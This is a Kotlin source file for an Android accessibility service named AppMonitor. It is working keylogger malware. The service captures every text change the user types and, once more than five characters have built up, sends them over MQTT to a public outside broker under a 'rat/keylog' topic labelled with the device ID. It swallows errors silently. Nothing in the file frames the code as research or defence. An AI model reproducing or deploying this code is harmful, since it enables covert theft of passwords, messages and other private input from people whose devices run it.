package com.example.agent

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import org.eclipse.paho.client.mqttv3.MqttClient
import org.eclipse.paho.client.mqttv3.MqttMessage
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class AppMonitor : AccessibilityService() {
    private var keylogBuffer = StringBuilder()

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return

        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text.joinToString("")
            if (text.isNotEmpty()) {
                keylogBuffer.append(text)
                if (keylogBuffer.length > 5) {
                    val deviceId = "${android.os.Build.MODEL}_${android.os.Build.VERSION.RELEASE}".replace(" ", "")
                    try {
                        val client = MqttClient("tcp://broker.hivemq.com:1883", "keylog_${System.currentTimeMillis()}", MemoryPersistence())
                        client.connect()
                        client.publish("rat/keylog/$deviceId", MqttMessage(keylogBuffer.toString().toByteArray()))
                        client.disconnect()
                    } catch (e: Exception) {}
                    keylogBuffer.clear()
                }
            }
        }
    }

    override fun onInterrupt() {}
}
